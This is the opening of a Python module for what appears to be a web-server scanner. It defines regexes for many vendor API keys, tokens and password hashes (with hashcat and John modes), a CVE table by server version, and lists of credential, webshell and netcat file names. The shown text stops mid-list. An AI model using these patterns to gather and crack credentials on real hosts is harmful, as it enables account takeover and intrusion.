import asyncio
import ipaddress
import socket
import time
from datetime import datetime
from typing import Optional, List, Dict, Any
import requests
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor
import re
from urllib.parse import urljoin, urlparse
import json
from pathlib import Path
import base64
import os
import random
import threading
from database import db
from api_key_tester import api_key_tester
from telegram_manager import telegram_manager
from cve_prober import run_active_probes
import aiohttp
import ssl

requests.packages.urllib3.disable_warnings()

# ============================================================================
# PRE-COMPILED REGEX PATTERNS (compiled once at module load for performance)
# ============================================================================

# Telegram Bot Token pattern
COMPILED_TELEGRAM_PATTERN = re.compile(r'\d{8,10}:[A-Za-z0-9_-]{35}')

# API key patterns - compiled for performance
# Rules: only patterns with specific vendor prefixes or strong structural context
# to avoid false positives. Generic hex/base64 patterns without context are excluded.
COMPILED_API_PATTERNS = {
    # AWS
    'aws_access_key': re.compile(r'AKIA[0-9A-Z]{16}'),

    # GitHub
    'github_token': re.compile(r'ghp_[0-9a-zA-Z]{36}'),
    'github_oauth': re.compile(r'gho_[0-9a-zA-Z]{36}'),
    'github_app_token': re.compile(r'(ghu|ghs)_[0-9a-zA-Z]{36}'),
    'github_refresh_token': re.compile(r'ghr_[0-9a-zA-Z]{36}'),
    'github_fine_grained': re.compile(r'github_pat_[a-zA-Z0-9]{22}_[a-zA-Z0-9]{59}'),

    # GitLab (specific prefix)
    'gitlab_pat': re.compile(r'glpat-[a-zA-Z0-9_-]{20,}'),
    'gitlab_ci_token': re.compile(r'glcit-[a-zA-Z0-9_-]{20,}'),

    # Slack
    'slack_token': re.compile(r'xox[baprs]-[0-9]{10,12}-[0-9]{10,12}-[0-9a-zA-Z]{24,32}'),
    'slack_webhook': re.compile(r'https://hooks\.slack\.com/services/T[a-zA-Z0-9_]+/B[a-zA-Z0-9_]+/[a-zA-Z0-9_]+'),

    # Stripe
    'stripe_secret_key': re.compile(r'sk_(live|test)_[0-9a-zA-Z]{24,}'),
    'stripe_publishable_key': re.compile(r'pk_(live|test)_[0-9a-zA-Z]{24,}'),
    'stripe_restricted_key': re.compile(r'rk_(live|test)_[0-9a-zA-Z]{24,}'),

    # Google
    'google_api': re.compile(r'AIza[0-9A-Za-z\-_]{35}'),
    'gcp_service_account': re.compile(r'"type"\s*:\s*"service_account"'),

    # Discord
    'discord_token': re.compile(r'[MN][A-Za-z\d]{23}\.[\w-]{6}\.[\w-]{27}'),
    'discord_webhook': re.compile(r'discord(?:app)?\.com/api/webhooks/\d+/[A-Za-z0-9_-]+'),

    # Private Keys
    'private_key': re.compile(r'-----BEGIN (?:RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----'),

    # AI/LLM API Keys
    'openai_api_key': re.compile(r'sk-[a-zA-Z0-9]{20}T3BlbkFJ[a-zA-Z0-9]{20}'),
    'openai_project_key': re.compile(r'sk-proj-[a-zA-Z0-9_-]{80,}'),
    'anthropic_api_key': re.compile(r'sk-ant-[a-zA-Z0-9_-]{40,}'),
    'huggingface_token': re.compile(r'hf_[a-zA-Z0-9]{34}'),
    'replicate_token': re.compile(r'r8_[a-zA-Z0-9]{40}'),
    'groq_api_key': re.compile(r'gsk_[a-zA-Z0-9]{52}'),

    # Cloud Providers
    # azure_storage_key only with AccountKey= context to avoid base64 false positives
    'azure_storage_key': re.compile(r'AccountKey=[a-zA-Z0-9+/]{86}=='),
    'digitalocean_token': re.compile(r'dop_v1_[a-f0-9]{64}'),

    # Payment Processors
    'square_access_token': re.compile(r'sq0atp-[a-zA-Z0-9_-]{22}'),
    'square_application': re.compile(r'sq0idp-[a-zA-Z0-9_-]{22}'),

    # E-commerce
    'shopify_api_key': re.compile(r'shpat_[a-fA-F0-9]{32}'),
    'shopify_shared_secret': re.compile(r'shpss_[a-fA-F0-9]{32}'),
    'shopify_access_token': re.compile(r'shpca_[a-fA-F0-9]{32}'),

    # Social Media
    'twitter_bearer': re.compile(r'AAAAAAAAAAAAAAAAAAA[a-zA-Z0-9%]{30,}'),
    'twitch_oauth': re.compile(r'oauth:[a-z0-9]{30}'),
    'instagram_access_token': re.compile(r'IGQV[a-zA-Z0-9_-]{20,}'),

    # Communication (twilio_api has SK prefix - specific enough; twilio_auth_token removed - too generic)
    'twilio_api': re.compile(r'SK[0-9a-fA-F]{32}'),
    'twilio_account_sid': re.compile(r'AC[a-zA-Z0-9]{32}'),
    'sendgrid_api': re.compile(r'SG\.[0-9A-Za-z\-_]{22}\.[0-9A-Za-z\-_]{43}'),
    'mailchimp_api': re.compile(r'[a-f0-9]{32}-us\d{1,2}'),
    'mailgun_api': re.compile(r'key-[0-9a-zA-Z]{32}'),

    # Package Managers
    'npm_token': re.compile(r'npm_[a-zA-Z0-9]{36}'),
    'pypi_token': re.compile(r'pypi-[a-zA-Z0-9_-]{50,}'),
    'rubygems_token': re.compile(r'rubygems_[a-f0-9]{48}'),

    # ngrok (only specific prefix variant; generic authtoken removed)
    'ngrok_api_key': re.compile(r'ngrok-[a-zA-Z0-9]{24,}'),

    # Database / Backend Services
    'supabase_service_key': re.compile(r'sbp_[a-f0-9]{40}'),
    'databricks_token': re.compile(r'dapi[a-fA-F0-9]{32}'),
    'cloudinary_url': re.compile(r'cloudinary://[0-9]+:[A-Za-z0-9_-]+@[a-z0-9]+'),

    # Other Services
    'heroku_api': re.compile(r'(?i)heroku.{0,30}[a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12}'),
    'jwt_token': re.compile(r'eyJ[A-Za-z0-9-_=]+\.eyJ[A-Za-z0-9-_=]+\.[A-Za-z0-9-_.+/=]+'),
    'firebase_api': re.compile(r'AAAA[a-zA-Z0-9_-]{7}:[a-zA-Z0-9_-]{140}'),
    'sentry_dsn': re.compile(r'https://[a-f0-9]{32}@[a-z0-9]+\.ingest\.sentry\.io/[0-9]+'),
    # algolia/datadog/cohere/linode/vultr removed - patterns too generic (match MD5/SHA256/any hex)
}

# AWS Secret Key pattern (needs context)
COMPILED_AWS_SECRET_PATTERN = re.compile(
    r'(?i)(aws.{0,20}secret.{0,20}key.{0,20}[=:]\s*["\']?)([A-Za-z0-9/+=]{40})(["\']?)'
)

# Database connection string patterns
COMPILED_DB_PATTERNS = [
    re.compile(r'mysql://[^:]+:[^@]+@[^/]+'),
    re.compile(r'postgresql://[^:]+:[^@]+@[^/]+'),
    re.compile(r'mongodb://[^:]+:[^@]+@[^/]+'),
    re.compile(r'mongodb\+srv://[^:]+:[^@]+@[^/]+'),
    re.compile(r'redis://[^:]+:[^@]+@[^/]+'),
    re.compile(r'amqp://[^:]+:[^@]+@[^/]+'),
    re.compile(r'mssql://[^:]+:[^@]+@[^/]+'),
]

# Email pattern
COMPILED_EMAIL_PATTERN = re.compile(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}')

# ============================================================================
# HASH METADATA - single source of truth for password-hash detection.
# Each entry carries the detection regex plus the metadata downstream tools need
# (hashcat -m mode, John format, display name), so the backend no longer relies
# on the frontend for hashcat-mode mapping. Modes per hashcat.net/wiki and the
# John the Ripper format list. `ingest=True` means auto-store during scans;
# `anchored=True` means the regex matches a full standalone hash string (used by
# the /identify endpoint, where we re.fullmatch the candidate).
# ============================================================================
HASH_METADATA = {
    # Unix/Linux crypt hashes (common in /etc/shadow, passwd files)
    'sha512_crypt_hash': {'name': 'SHA-512 Crypt', 'regex': r'\$6\$(?:rounds=\d+\$)?[./A-Za-z0-9]{1,16}\$[./A-Za-z0-9]{86}', 'hashcat_mode': 1800, 'john_format': 'sha512crypt', 'ingest': True, 'identify': True},
    'sha256_crypt_hash': {'name': 'SHA-256 Crypt', 'regex': r'\$5\$(?:rounds=\d+\$)?[./A-Za-z0-9]{1,16}\$[./A-Za-z0-9]{43}', 'hashcat_mode': 7400, 'john_format': 'sha256crypt', 'ingest': True, 'identify': True},
    'md5_crypt_hash': {'name': 'MD5 Crypt', 'regex': r'\$1\$[./A-Za-z0-9]{1,8}\$[./A-Za-z0-9]{22}', 'hashcat_mode': 500, 'john_format': 'md5crypt', 'ingest': True, 'identify': True},
    'bcrypt_hash': {'name': 'bcrypt', 'regex': r'\$2[aby]?\$\d{1,2}\$[./A-Za-z0-9]{53}', 'hashcat_mode': 3200, 'john_format': 'bcrypt', 'ingest': True, 'identify': True},
    # des_crypt removed: \b[./A-Za-z0-9]{13}\b matches any 13-char word (false positives)

    # Modern password hashes
    'argon2_hash': {'name': 'Argon2', 'regex': r'\$argon2(i|d|id)\$v=\d+\$m=\d+,t=\d+,p=\d+\$[A-Za-z0-9+/]+\$[A-Za-z0-9+/]+', 'hashcat_mode': 34000, 'john_format': 'argon2', 'ingest': True, 'identify': True},
    'scrypt_hash': {'name': 'scrypt', 'regex': r'\$scrypt\$[A-Za-z0-9+/=]+', 'hashcat_mode': 8900, 'john_format': 'scrypt', 'ingest': True, 'identify': True},
    'yescrypt_hash': {'name': 'yescrypt', 'regex': r'\$y\$[./A-Za-z0-9]+\$[./A-Za-z0-9]+\$[./A-Za-z0-9]+', 'hashcat_mode': None, 'john_format': 'crypt', 'ingest': True, 'identify': True},

    # Database hashes
    'mysql_hash': {'name': 'MySQL 4.1+', 'regex': r'\*[A-F0-9]{40}', 'hashcat_mode': 300, 'john_format': 'mysql-sha1', 'ingest': True, 'identify': True},
    # mysql_old_hash removed: 16 hex chars appear too frequently in normal content
    'mssql_hash': {'name': 'MSSQL 2005', 'regex': r'0x0100[A-Fa-f0-9]{88}', 'hashcat_mode': 132, 'john_format': 'mssql05', 'ingest': True, 'identify': True},
    'postgres_md5_hash': {'name': 'PostgreSQL MD5', 'regex': r'md5[a-f0-9]{32}', 'hashcat_mode': 12, 'john_format': 'postgres', 'ingest': True, 'identify': True},

    # Windows hashes
    'ntlm_hash': {'name': 'NTLM (LM:NTLM)', 'regex': r'\b[A-Fa-f0-9]{32}:[A-Fa-f0-9]{32}\b', 'hashcat_mode': 1000, 'john_format': 'nt', 'ingest': True, 'identify': False},
    'ntlm_only_hash': {'name': 'NTLM', 'regex': r'(?i)(?:ntlm|hash)[:\s]*([A-Fa-f0-9]{32})\b', 'hashcat_mode': 1000, 'john_format': 'nt', 'ingest': True, 'identify': False},

    # Framework-specific
    'phpass_hash': {'name': 'phpass (WordPress/phpBB)', 'regex': r'\$P\$[./A-Za-z0-9]{31}', 'hashcat_mode': 400, 'john_format': 'phpass', 'ingest': True, 'identify': True},
    'drupal_hash': {'name': 'Drupal 7+', 'regex': r'\$S\$[./A-Za-z0-9]{52}', 'hashcat_mode': 7900, 'john_format': 'drupal7', 'ingest': True, 'identify': True},
    'django_pbkdf2': {'name': 'Django PBKDF2-SHA256', 'regex': r'pbkdf2_sha256\$\d+\$[A-Za-z0-9+/]+\$[A-Za-z0-9+/=]+', 'hashcat_mode': 10000, 'john_format': 'django', 'ingest': True, 'identify': True},
    'laravel_hash': {'name': 'Laravel (bcrypt)', 'regex': r'\$2y\$\d{1,2}\$[./A-Za-z0-9]{53}', 'hashcat_mode': 3200, 'john_format': 'bcrypt', 'ingest': True, 'identify': True},

    # APR1 (Apache htpasswd)
    'apr1_hash': {'name': 'APR1 (Apache md5)', 'regex': r'\$apr1\$[./A-Za-z0-9]{1,8}\$[./A-Za-z0-9]{22}', 'hashcat_mode': 1600, 'john_format': 'md5apr1', 'ingest': True, 'identify': True},

    # Raw hashes - identify-only (too generic to auto-ingest without context, but
    # the /identify endpoint should still recognise a pasted bare hash).
    'md5_hash': {'name': 'MD5 / raw', 'regex': r'[a-f0-9]{32}', 'hashcat_mode': 0, 'john_format': 'raw-md5', 'ingest': False, 'identify': True, 'flags': re.IGNORECASE},
    'sha1_hash': {'name': 'SHA-1 / raw', 'regex': r'[a-f0-9]{40}', 'hashcat_mode': 100, 'john_format': 'raw-sha1', 'ingest': False, 'identify': True, 'flags': re.IGNORECASE},
    'sha256_hash': {'name': 'SHA-256 / raw', 'regex': r'[a-f0-9]{64}', 'hashcat_mode': 1400, 'john_format': 'raw-sha256', 'ingest': False, 'identify': True, 'flags': re.IGNORECASE},
    'sha512_hash': {'name': 'SHA-512 / raw', 'regex': r'[a-f0-9]{128}', 'hashcat_mode': 1700, 'john_format': 'raw-sha512', 'ingest': False, 'identify': True, 'flags': re.IGNORECASE},
}

# Mapping helpers exposed to the API layer.
HASHCAT_MODES = {k: v['hashcat_mode'] for k, v in HASH_METADATA.items()}
JOHN_FORMATS = {k: v['john_format'] for k, v in HASH_METADATA.items()}

# Compiled patterns used by file scanning. Raw hashes (md5/sha*) are excluded
# here because scan_file_for_secrets handles them separately via context search;
# they remain in HASH_METADATA for the /identify endpoint.
COMPILED_HASH_PATTERNS = {
    k: re.compile(v['regex'], v.get('flags', 0))
    for k, v in HASH_METADATA.items()
    if v.get('ingest')
}

# Standalone hash patterns with context
COMPILED_STANDALONE_HASH_CONTEXT = re.compile(
    r'(?i)(password|passwd|hash|secret|credential|auth)[^a-zA-Z0-9]*[:=][^a-zA-Z0-9]*'
)
COMPILED_MD5_PATTERN = re.compile(r'([a-f0-9]{32})\b', re.IGNORECASE)
COMPILED_SHA1_PATTERN = re.compile(r'([a-f0-9]{40})\b', re.IGNORECASE)
COMPILED_SHA256_PATTERN = re.compile(r'([a-f0-9]{64})\b', re.IGNORECASE)

# Version parsing pattern
COMPILED_VERSION_PATTERN = re.compile(r'(\d+\.[\d.]+)')

DISCORD_WEBHOOK_URL = os.getenv('DISCORD_WEBHOOK_URL', '')

# ============================================================================
# EXPANDED CVE DATABASE - Known critical vulnerabilities for web servers
# ============================================================================
CRITICAL_VULNS = {
    'apache': [
        # Critical RCE and Path Traversal
        {'version_range': ['2.4.49', '2.4.50'], 'cve': 'CVE-2021-41773', 'severity': 'CRITICAL', 'description': 'Path traversal and RCE via mod_cgi'},
        {'version_range': ['2.4.49', '2.4.51'], 'cve': 'CVE-2021-42013', 'severity': 'CRITICAL', 'description': 'Path traversal bypass (fix for CVE-2021-41773)'},
        {'version_range': ['2.4.0', '2.4.48'], 'cve': 'CVE-2021-40438', 'severity': 'CRITICAL', 'description': 'mod_proxy SSRF vulnerability'},
        {'version_range': ['2.4.17', '2.4.38'], 'cve': 'CVE-2019-0211', 'severity': 'CRITICAL', 'description': 'Local privilege escalation via scoreboard'},
        {'version_range': ['2.4.0', '2.4.39'], 'cve': 'CVE-2019-0215', 'severity': 'CRITICAL', 'description': 'mod_ssl access control bypass'},
        {'version_range': ['2.4.0', '2.4.46'], 'cve': 'CVE-2020-11984', 'severity': 'CRITICAL', 'description': 'mod_proxy_uwsgi buffer overflow'},
        {'version_range': ['2.4.0', '2.4.52'], 'cve': 'CVE-2022-22720', 'severity': 'CRITICAL', 'description': 'HTTP request smuggling'},
        {'version_range': ['2.4.0', '2.4.53'], 'cve': 'CVE-2022-31813', 'severity': 'CRITICAL', 'description': 'mod_proxy X-Forwarded-For header bypass'},

        # High severity (RCE, memory corruption, or meaningful auth bypass only)
        {'version_range': ['2.4.0', '2.4.41'], 'cve': 'CVE-2019-10097', 'severity': 'HIGH', 'description': 'mod_http2 memory corruption'},
        {'version_range': ['2.4.0', '2.4.51'], 'cve': 'CVE-2021-44790', 'severity': 'HIGH', 'description': 'mod_lua buffer overflow'},
        {'version_range': ['2.4.0', '2.4.55'], 'cve': 'CVE-2023-25690', 'severity': 'HIGH', 'description': 'HTTP request splitting'},
    ],
    'nginx': [
        # Critical
        {'version_range': ['0.6.18', '1.20.0'], 'cve': 'CVE-2021-23017', 'severity': 'CRITICAL', 'description': 'DNS resolver off-by-one heap write'},
        {'version_range': ['1.1.3', '1.23.2'], 'cve': 'CVE-2022-41741', 'severity': 'CRITICAL', 'description': 'mp4 module memory corruption'},
        {'version_range': ['1.1.3', '1.23.2'], 'cve': 'CVE-2022-41742', 'severity': 'CRITICAL', 'description': 'mp4 module memory disclosure'},

        # High severity (memory corruption / request smuggling exploitable in attack chains)
        {'version_range': ['0.5.6', '1.13.2'], 'cve': 'CVE-2017-7529', 'severity': 'HIGH', 'description': 'Integer overflow in range filter'},
        {'version_range': ['0.1.0', '1.5.11'], 'cve': 'CVE-2014-0133', 'severity': 'HIGH', 'description': 'SPDY heap buffer overflow'},
    ],
    'iis': [
        # Critical RCE
        {'version': '7.5', 'cve': 'CVE-2015-1635', 'severity': 'CRITICAL', 'description': 'HTTP.sys RCE (MS15-034)'},
        {'version': '10.0', 'cve': 'CVE-2022-21907', 'severity': 'CRITICAL', 'description': 'HTTP Protocol Stack RCE'},
        {'version': '8.5', 'cve': 'CVE-2017-7269', 'severity': 'CRITICAL', 'description': 'WebDAV ScStoragePathFromUrl buffer overflow'},
        {'version_range': ['6.0', '10.0'], 'cve': 'CVE-2021-31166', 'severity': 'CRITICAL', 'description': 'HTTP Protocol Stack RCE (wormable)'},
        {'version_range': ['7.0', '10.0'], 'cve': 'CVE-2020-0645', 'severity': 'CRITICAL', 'description': 'IIS Denial of Service'},

        # High severity
        {'version_range': ['7.0', '10.0'], 'cve': 'CVE-2019-1372', 'severity': 'HIGH', 'description': 'Azure App Service RCE'},
        {'version_range': ['7.5', '10.0'], 'cve': 'CVE-2018-8476', 'severity': 'HIGH', 'description': 'FTP Service RCE'},
        {'version_range': ['6.0', '8.5'], 'cve': 'CVE-2014-4078', 'severity': 'HIGH', 'description': 'Directory traversal bypass'},
    ],
    'lighttpd': [
        # High severity
        {'version_range': ['1.4.0', '1.4.54'], 'cve': 'CVE-2018-19052', 'severity': 'HIGH', 'description': 'Path traversal via url-path-2f-decode'},
        {'version_range': ['1.4.0', '1.4.50'], 'cve': 'CVE-2018-25103', 'severity': 'HIGH', 'description': 'HTTP request smuggling'},
        {'version_range': ['1.4.0', '1.4.66'], 'cve': 'CVE-2022-22707', 'severity': 'HIGH', 'description': 'Heap use-after-free'},
        {'version_range': ['1.4.0', '1.4.67'], 'cve': 'CVE-2022-37797', 'severity': 'HIGH', 'description': 'NULL pointer dereference in mod_wstunnel'},

    ],
    'tomcat': [
        # Critical RCE
        {'version_range': ['8.5.0', '8.5.50'], 'cve': 'CVE-2020-1938', 'severity': 'CRITICAL', 'description': 'AJP Request Injection (Ghostcat)'},
        {'version_range': ['7.0.0', '7.0.99'], 'cve': 'CVE-2020-1938', 'severity': 'CRITICAL', 'description': 'AJP Request Injection (Ghostcat)'},
        {'version_range': ['9.0.0', '9.0.30'], 'cve': 'CVE-2020-1938', 'severity': 'CRITICAL', 'description': 'AJP Request Injection (Ghostcat)'},
        {'version_range': ['8.0.0', '8.0.52'], 'cve': 'CVE-2019-0232', 'severity': 'CRITICAL', 'description': 'CGI Servlet RCE (Windows)'},
        {'version_range': ['9.0.0', '9.0.17'], 'cve': 'CVE-2019-0232', 'severity': 'CRITICAL', 'description': 'CGI Servlet RCE (Windows)'},
        {'version_range': ['7.0.0', '7.0.108'], 'cve': 'CVE-2021-25329', 'severity': 'CRITICAL', 'description': 'Session persistence RCE'},
        {'version_range': ['8.5.0', '8.5.63'], 'cve': 'CVE-2021-25329', 'severity': 'CRITICAL', 'description': 'Session persistence RCE'},
        {'version_range': ['9.0.0', '9.0.43'], 'cve': 'CVE-2021-25329', 'severity': 'CRITICAL', 'description': 'Session persistence RCE'},
        {'version_range': ['10.0.0', '10.0.22'], 'cve': 'CVE-2022-29885', 'severity': 'CRITICAL', 'description': 'JMX remote code execution'},
        {'version_range': ['10.1.0', '10.1.0'], 'cve': 'CVE-2022-29885', 'severity': 'CRITICAL', 'description': 'JMX remote code execution'},

        # High severity
        {'version_range': ['8.5.0', '8.5.78'], 'cve': 'CVE-2022-23181', 'severity': 'HIGH', 'description': 'Time-of-check time-of-use file upload'},
        {'version_range': ['9.0.0', '9.0.62'], 'cve': 'CVE-2022-23181', 'severity': 'HIGH', 'description': 'Time-of-check time-of-use file upload'},
        {'version_range': ['10.0.0', '10.0.20'], 'cve': 'CVE-2022-23181', 'severity': 'HIGH', 'description': 'Time-of-check time-of-use file upload'},
        # 2025
        {'version_range': ['11.0.0', '11.0.2'], 'cve': 'CVE-2025-24813', 'severity': 'CRITICAL', 'description': 'Partial PUT RCE - unauthenticated remote code execution'},
        {'version_range': ['10.1.0', '10.1.34'], 'cve': 'CVE-2025-24813', 'severity': 'CRITICAL', 'description': 'Partial PUT RCE - unauthenticated remote code execution'},
        {'version_range': ['9.0.0', '9.0.98'], 'cve': 'CVE-2025-24813', 'severity': 'CRITICAL', 'description': 'Partial PUT RCE - unauthenticated remote code execution'},
    ],
    'jetty': [
        # Critical (path traversal / auth bypass only)
        {'version_range': ['9.4.0', '9.4.43'], 'cve': 'CVE-2021-34429', 'severity': 'CRITICAL', 'description': 'Ambiguous URI path encoding (auth bypass)'},
        {'version_range': ['10.0.0', '10.0.6'], 'cve': 'CVE-2021-34429', 'severity': 'CRITICAL', 'description': 'Ambiguous URI path encoding (auth bypass)'},
        {'version_range': ['11.0.0', '11.0.6'], 'cve': 'CVE-2021-34429', 'severity': 'CRITICAL', 'description': 'Ambiguous URI path encoding (auth bypass)'},
        # DoS-only CVEs (26048, 26049, 28165) removed
    ],
    # caddy removed: rarely encountered in wild, no RCE/LFI CVEs available
    'openresty': [
        # High severity (inherits many nginx CVEs)
        {'version_range': ['1.15.0', '1.19.3'], 'cve': 'CVE-2021-23017', 'severity': 'CRITICAL', 'description': 'DNS resolver off-by-one (nginx)'},
        {'version_range': ['1.0.0', '1.21.4'], 'cve': 'CVE-2022-41741', 'severity': 'CRITICAL', 'description': 'mp4 module memory corruption (nginx)'},
    ],
    'haproxy': [
        # Critical
        {'version_range': ['2.0.0', '2.0.29'], 'cve': 'CVE-2023-0836', 'severity': 'CRITICAL', 'description': 'HTTP/2 HPACK integer overflow'},
        {'version_range': ['2.2.0', '2.2.27'], 'cve': 'CVE-2023-0836', 'severity': 'CRITICAL', 'description': 'HTTP/2 HPACK integer overflow'},
        {'version_range': ['2.4.0', '2.4.21'], 'cve': 'CVE-2023-0836', 'severity': 'CRITICAL', 'description': 'HTTP/2 HPACK integer overflow'},
        {'version_range': ['2.6.0', '2.6.8'], 'cve': 'CVE-2023-0836', 'severity': 'CRITICAL', 'description': 'HTTP/2 HPACK integer overflow'},

        # High severity
        {'version_range': ['2.0.0', '2.0.24'], 'cve': 'CVE-2021-40346', 'severity': 'HIGH', 'description': 'HTTP request smuggling'},
        {'version_range': ['2.2.0', '2.2.16'], 'cve': 'CVE-2021-40346', 'severity': 'HIGH', 'description': 'HTTP request smuggling'},
        {'version_range': ['2.3.0', '2.3.13'], 'cve': 'CVE-2021-40346', 'severity': 'HIGH', 'description': 'HTTP request smuggling'},
        {'version_range': ['2.4.0', '2.4.3'], 'cve': 'CVE-2021-40346', 'severity': 'HIGH', 'description': 'HTTP request smuggling'},
    ],
    'php': [
        # Critical
        {'version_range': ['5.0.0', '8.1.0'], 'cve': 'CVE-2019-11043', 'severity': 'CRITICAL', 'description': 'PHP-FPM RCE (Nginx + path_info)'},
        {'version_range': ['8.0.0', '8.0.12'], 'cve': 'CVE-2021-21703', 'severity': 'CRITICAL', 'description': 'PHP-FPM heap buffer overflow'},
        {'version_range': ['5.0.0', '8.3.7'], 'cve': 'CVE-2024-4577', 'severity': 'CRITICAL', 'description': 'CGI argument injection (Windows)'},

        # High severity
        {'version_range': ['7.0.0', '7.4.29'], 'cve': 'CVE-2022-31626', 'severity': 'HIGH', 'description': 'pdo_mysql buffer overflow'},
        {'version_range': ['8.0.0', '8.0.19'], 'cve': 'CVE-2022-31626', 'severity': 'HIGH', 'description': 'pdo_mysql buffer overflow'},
        {'version_range': ['8.1.0', '8.1.6'], 'cve': 'CVE-2022-31626', 'severity': 'HIGH', 'description': 'pdo_mysql buffer overflow'},
    ],
    'weblogic': [
        # Critical RCE
        {'version_range': ['10.3.6', '12.2.1.4'], 'cve': 'CVE-2020-14882', 'severity': 'CRITICAL', 'description': 'Console RCE (no auth)'},
        {'version_range': ['10.3.6', '14.1.1'], 'cve': 'CVE-2021-2109', 'severity': 'CRITICAL', 'description': 'JNDI injection RCE'},
        {'version_range': ['10.3.6', '14.1.1'], 'cve': 'CVE-2022-21350', 'severity': 'CRITICAL', 'description': 'T3/IIOP deserialization RCE'},
        {'version_range': ['12.1.3', '14.1.1'], 'cve': 'CVE-2023-21839', 'severity': 'CRITICAL', 'description': 'IIOP deserialization RCE'},

        # High severity
        {'version_range': ['10.3.6', '12.2.1.4'], 'cve': 'CVE-2020-14883', 'severity': 'HIGH', 'description': 'Post-auth RCE via console'},
    ],
    'jboss': [
        # Critical
        {'version_range': ['4.0.0', '7.1.3'], 'cve': 'CVE-2017-12149', 'severity': 'CRITICAL', 'description': 'Java deserialization RCE'},
        {'version_range': ['5.0.0', '7.1.3'], 'cve': 'CVE-2017-7504', 'severity': 'CRITICAL', 'description': 'JMXInvokerServlet RCE'},

        # High severity
        {'version_range': ['4.0.0', '7.5.0'], 'cve': 'CVE-2015-7501', 'severity': 'HIGH', 'description': 'Apache Commons deserialization'},
    ],
    'coldfusion': [
        {'version_range': ['2018.0', '2018.16'], 'cve': 'CVE-2023-26360', 'severity': 'CRITICAL', 'description': 'Access control bypass RCE'},
        {'version_range': ['2021.0', '2021.6'], 'cve': 'CVE-2023-26360', 'severity': 'CRITICAL', 'description': 'Access control bypass RCE'},
        {'version_range': ['2018.0', '2018.17'], 'cve': 'CVE-2023-29300', 'severity': 'CRITICAL', 'description': 'Deserialization RCE'},
        {'version_range': ['2021.0', '2021.7'], 'cve': 'CVE-2023-29300', 'severity': 'CRITICAL', 'description': 'Deserialization RCE'},
        {'version_range': ['2023.0', '2023.1'], 'cve': 'CVE-2023-29300', 'severity': 'CRITICAL', 'description': 'Deserialization RCE'},
        {'version_range': ['2023.0', '2023.6'], 'cve': 'CVE-2024-53961', 'severity': 'CRITICAL', 'description': 'Path traversal arbitrary file read'},
        {'version_range': ['2021.0', '2021.13'], 'cve': 'CVE-2024-53961', 'severity': 'CRITICAL', 'description': 'Path traversal arbitrary file read'},
    ],
    # ---- 2024/2025 web application CVEs detectable via active probe ----
    # Detection happens in check_cve_active_probes(); version ranges here
    # are used only when a Server header reveals the product version.
    'ivanti_connect_secure': [
        {'version_range': ['22.0.0', '22.7.2'], 'cve': 'CVE-2024-21887', 'severity': 'CRITICAL', 'description': 'Command injection RCE (no auth) in web component'},
        {'version_range': ['22.0.0', '22.7.2'], 'cve': 'CVE-2024-21893', 'severity': 'CRITICAL', 'description': 'SSRF in SAML component (auth bypass)'},
        {'version_range': ['22.0.0', '22.7.3'], 'cve': 'CVE-2025-0282', 'severity': 'CRITICAL', 'description': 'Stack buffer overflow RCE (no auth)'},
    ],
    'panos': [
        {'version_range': ['10.2.0', '10.2.9'], 'cve': 'CVE-2024-0012', 'severity': 'CRITICAL', 'description': 'Auth bypass in management web interface'},
        {'version_range': ['11.0.0', '11.0.4'], 'cve': 'CVE-2024-0012', 'severity': 'CRITICAL', 'description': 'Auth bypass in management web interface'},
        {'version_range': ['11.1.0', '11.1.4'], 'cve': 'CVE-2024-0012', 'severity': 'CRITICAL', 'description': 'Auth bypass in management web interface'},
        {'version_range': ['10.2.0', '10.2.9'], 'cve': 'CVE-2024-9474', 'severity': 'HIGH', 'description': 'Privilege escalation via web interface'},
    ],
    'ofbiz': [
        {'version_range': ['18.12.0', '18.12.14'], 'cve': 'CVE-2024-38856', 'severity': 'CRITICAL', 'description': 'Unauthenticated RCE via override view'},
        {'version_range': ['18.12.0', '18.12.15'], 'cve': 'CVE-2024-45195', 'severity': 'CRITICAL', 'description': 'Auth bypass via direct request to view'},
    ],
    'jenkins': [
        {'version_range': ['2.0', '2.441'], 'cve': 'CVE-2024-23897', 'severity': 'CRITICAL', 'description': 'CLI arbitrary file read via @-notation'},
        {'version_range': ['2.0', '2.470'], 'cve': 'CVE-2024-43044', 'severity': 'CRITICAL', 'description': 'Agent-to-controller arbitrary file read'},
    ],
    'confluence': [
        {'version_range': ['8.0.0', '8.9.3'], 'cve': 'CVE-2024-21683', 'severity': 'CRITICAL', 'description': 'RCE via macro execution (authenticated)'},
        {'version_range': ['8.0.0', '8.5.8'], 'cve': 'CVE-2024-21684', 'severity': 'HIGH', 'description': 'Reflected XSS via page title'},
    ],
    'crushftp': [
        {'version_range': ['10.0.0', '10.7.0'], 'cve': 'CVE-2024-4040', 'severity': 'CRITICAL', 'description': 'VFS escape / unauthenticated file read'},
        {'version_range': ['11.0.0', '11.1.0'], 'cve': 'CVE-2024-4040', 'severity': 'CRITICAL', 'description': 'VFS escape / unauthenticated file read'},
    ],
    'nextjs': [
        # No useful version in Server header; detection via active probe only
        {'version_range': ['13.0.0', '14.2.24'], 'cve': 'CVE-2025-29927', 'severity': 'CRITICAL', 'description': 'Middleware authorization bypass via x-middleware-subrequest header'},
    ],
}

INTERESTING_PATTERNS = {
    'config': ['.env', 'config.php', 'config.json', 'settings.php', 'database.yml',
               'wp-config.php', '.htpasswd', 'web.config', 'app.config'],
    'credentials': ['password', 'credentials', 'auth', 'users.txt', 'passwd',
                    'shadow', 'htpasswd', 'user.txt'],
    'upload': ['upload.php', 'uploader.php', 'fileupload', 'upload_file.php',
               'file_upload.php', 'uploadfile.php'],
    'backup': ['.sql', '.zip', '.tar.gz', '.bak', 'backup', 'dump.sql',
               '.tar', '.rar', 'database.sql'],
    'sensitive': ['id_rsa', '.pem', '.key', 'private', 'secret', 'privatekey',
                  '.pfx', '.p12'],
    'malicious': ['shell.php', 'webshell', 'backdoor', 'c99.php', 'r57.php',
                  'cmd.php', 'exploit', 'payload', 'reverse_shell', 'mimikatz',
                  'metasploit', 'rootkit', 'keylogger', 'ransomware', 'crypter',
                  '.exe', '.bat', '.vbs', '.ps1', '.sh', 'nc.exe', 'netcat'],
    'source_code': ['.js', '.py', '.php', '.txt', '.log', '.conf', '.cfg',
